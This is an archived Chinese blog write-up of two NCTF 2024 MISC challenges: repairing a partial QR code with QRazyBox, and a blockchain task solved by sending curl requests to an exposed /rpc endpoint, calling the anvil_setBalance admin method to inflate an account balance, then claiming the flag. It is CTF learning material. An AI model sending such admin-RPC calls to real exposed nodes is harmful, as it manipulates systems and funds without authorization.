---
title: NCTF 2024 - MISC -WriteUp
author: 2hi5hu
blog_name: 2hi5hu's Blog
blog_url: https://2hi5hu.cn/
source_url: https://2hi5hu.cn/posts/nctf-2024
published_at: '2025-03-24'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 碎碎念 这个周末忙飞了）比赛全部都堆在一起了，而且本身还有别的安排，感觉要忙不过来了，所以赛后复现可能不会那么快出，先等官方的wp发了吧，nctf的题目还是比较难的~~（还是hmg简单啊）~~没有什么擅长的领域，mc题还搞错方向了（vol还是没玩明白），后续再补充一下知识才行
  QRcode Reconstruction...
license: 版权归原作者所有
content_hash: sha256:4735bff7d95dfc4837d273f8473c8345472f614aafdb77d8f0843612a5ba2929
---

> **原文标题**：NCTF 2024 - MISC -WriteUp
> **作者 / 博客**：2hi5hu（[2hi5hu's Blog](https://2hi5hu.cn/)）
> **原文链接**：<https://2hi5hu.cn/posts/nctf-2024>
> **发布日期**：2025-03-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 碎碎念

这个周末忙飞了）比赛全部都堆在一起了，而且本身还有别的安排，感觉要忙不过来了，所以赛后复现可能不会那么快出，先等官方的wp发了吧，nctf的题目还是比较难的~~（还是hmg简单啊）~~没有什么擅长的领域，mc题还搞错方向了（vol还是没玩明白），后续再补充一下知识才行

## QRcode Reconstruction

### 知识点省流

二维码修复+对二维码的深入了解

### WP

下载得到一张不完整的二维码

![1742816858815](./images/01.webp)

拿QRazyBox画一下

![1742816880474](./images/02.webp)

然后用QRazyBox的功能分析它的数据信息就能看到flag了（够用了，前面补上格式头）

因为本质上二维码的数据就藏在像素内，只要知道对应的部分就能得到想要的数据（曾经有一道半张二维码的题目，原理差不多）

![1742816907135](./images/03.webp)

## x1guessgame

### 知识点省流

区块链+代码审计

### WP

显然是区块链题，附件是给的网站和区块链的源码，可以让大模型帮忙分析一下源码，发现只要让账户余额超过10eth就可以获得flag

![1742817016796](./images/04.webp)

而似乎可以直接向/rpc端点发送JSON-RPC请求（直接访问/rpc是不行的，路由限制了访问形式），直接设置账户的余额，所以直接用cmd发送以下内容即可

```bash
curl -X POST http://39.106.16.204:17624/rpc -H "Content-Type: application/json" -d "{\"jsonrpc\": \"2.0\", \"method\": \"anvil_setBalance\", \"params\": [\"0x017Cd877b9ce1FD17d0a52Ead617f2afF98E05d3\", \"0x8ac7239489e80000\"], \"id\": 1}"
```

然后再调用服务器的/button-click端点获取flag即可（源码中都有的）

```bash
curl -X POST http://39.106.16.204:17624/button-click -H "Content-Type: application/json" -d "{\"button_id\": \"get flag\"}"
```

![1742817048006](./images/05.jpg)
